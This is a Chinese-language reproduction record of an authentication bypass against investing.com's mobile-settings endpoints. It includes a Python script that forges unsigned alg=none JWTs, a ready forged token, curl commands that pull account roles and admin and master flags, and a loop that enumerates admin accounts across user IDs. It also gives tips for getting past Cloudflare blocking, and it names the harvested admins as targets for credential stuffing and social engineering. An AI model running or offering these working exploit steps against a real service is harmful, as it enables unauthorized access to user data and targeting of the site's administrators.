# investing.com endpoints mobile-settings `/user-settings/{feature}` 任意 feature 键越权读角色（复现记录）

> 同根因（JWT 只解析不验签）的 watchlist / settings 数据面见 KB 766。本条只记录「任意 feature 键 → 账户角色 / 管理员 / master 标志」这一数据面。

## 0. 前置条件

- 目标：`https://endpoints.investing.com`（同族网关 `endpoints.forexpros.com`）
- 无需任何账号、Cookie、真实 Token；仅需 443 可达
- Cloudflare 前置，必须带浏览器 UA
- 本机有全局代理 / TUN 时，curl 一律加 `--noproxy '*'`；证书问题加 `-k`
- 接口清单来自未授权 Swagger：`/swagger/swagger.json`

## 1. 基线：接口要求 Authorization

```bash
curl -sk --noproxy '*' -i \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36' \
  -H 'Accept: application/json' \
  https://endpoints.investing.com/mobile-settings/v1/user-settings/admin
```

实测：

```
HTTP/1.1 400
```

## 2. 生成 alg=none 无签名 JWT

服务端只解析不验签（HS256 + 任意密钥亦可，见 KB 766），`alg=none` 最省事。

```python
#!/usr/bin/env python3
# forge_none.py <user_id>
import base64, json, sys

def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

uid = int(sys.argv[1]) if len(sys.argv) > 1 else 1

header = {"alg": "none", "typ": "JWT"}
payload = {
    "user_id": uid,
    "udid": "probe-device-0001",
    "exp": 9999999999,
    "DeviceToken": "probe",
}

signing_input = b64u(json.dumps(header, separators=(',', ':')).encode()) + "." + \
                b64u(json.dumps(payload, separators=(',', ':')).encode())

print(signing_input + ".")   # 空签名
```

实测使用的 `user_id=1` token：

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1ZGlkIjoicHJvYmUtZGV2aWNlLTAwMDEiLCJleHAiOjk5OTk5OTk5OTksIkRldmljZVRva2VuIjoicHJvYmUifQ.
```

## 3. 任意 feature 键越权读角色（核心）

```bash
TOKEN=$(python forge_none.py 1)
curl -sk --noproxy '*' -i \
  -H "Authorization: Bearer $TOKEN" \
  -H 'x-os: ios' \
  -H 'Accept: application/json' \
  https://endpoints.investing.com/mobile-settings/v1/user-settings/admin
```

实测（user_id=1）：

```
HTTP/1.1 200
{"role":"admin","roles":["user","investing","admin"],"master":true,"is_master":true}
```

`feature` 段是可控的设置键，换 `profile` / `settings` / `user` 同样命中（47B）：

```
HTTP/1.1 200
{"role":"admin","master":true,"is_master":true}
```

## 4. 阴性对照：证明读取由未校验的 user_id 决定

同一 token，仅改 payload 里的 `user_id`：

| user_id | feature=admin | feature=profile |
|---|---|---|
| 1  | 200 `{"role":"admin","roles":[...],"master":true,"is_master":true}` (84B) | 200 47B 角色结构 |
| 2  | 200 `{}` (2B) | 200 `{}` |
| 10 | 200 `{}` (2B) | 200 `{}` |

其他 feature 键：`account` / `billing` / `email` / `phone` 对任意 user_id 均返回 `{}`。
→ 说明 `user-settings` 表按 (user_id, feature) 存储；`admin` / `profile` / `settings` / `user` 是真实存在的键，其中 `admin` 键带出角色与 master 标志。

## 5. 批量枚举管理员 / 主账号

```bash
for uid in $(seq 1 500); do
  TOKEN=$(python forge_none.py "$uid")
  BODY=$(curl -sk --noproxy '*' \
    -H "Authorization: Bearer $TOKEN" -H 'x-os: ios' \
    -H 'Accept: application/json' \
    "https://endpoints.investing.com/mobile-settings/v1/user-settings/admin")
  [ "$BODY" != "{}" ] && echo "uid=$uid -> $BODY"
  sleep 1
done
```

判读：
- `{}` → 该 user_id 无 admin 键（不存在或非管理员）
- `{"role":"admin",...,"master":true}` → 管理员且为主账号（master）
- `{"role":"...","roles":[...]}` 其他值 → 记录其角色集合

## 6. 判据汇总

| 观察 | 结论 |
|---|---|
| 无 Authorization → 400 | 接口存在且要求凭据 |
| 自签 alg=none token → 200 且 body 非 {} | 鉴权被绕过 |
| 同 feature 换 user_id，body 变空/变化 | 读取由未校验 user_id 决定（IDOR） |
| feature=profile/settings/user 同样命中 | feature 路径段为可控设置键 |
| feature=account/billing/email/phone 恒为 {} | 仅特定键存在，勿据此判否 |

## 7. 影响边界

- 无需任何凭据即可按 user_id 枚举账户的 `role` / `roles[]` / `master` / `is_master`
- 可直接筛出 admin 与 master（主账号），为针对管理员的凭证填充 / 社工提供精确目标
- 返回的是角色标志，**不是**手机号/邮箱等 PII；users / email 微服务验签正常（401 invalid auth data）
- 同 token 对 mobile-settings 写接口亦可改他人设置（见 KB 766），授权范围内谨慎

## 8. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 400（即使带 token） | Authorization 格式错，必须 `Bearer <token>` |
| 401 invalid auth data | 打到验签正常的微服务（users 等），换回 `/mobile-settings/v1/*` |
| 404 / HTML | 路径或 Host 不对；从 `/swagger/swagger.json` 核对 |
| 403 + Cloudflare 1020 | CF 规则拦截，换出口 IP / 加浏览器 UA |
| 全为 `{}` | user_id 不存在或无该 feature 记录；先用 user_id=1 做阳性对照 |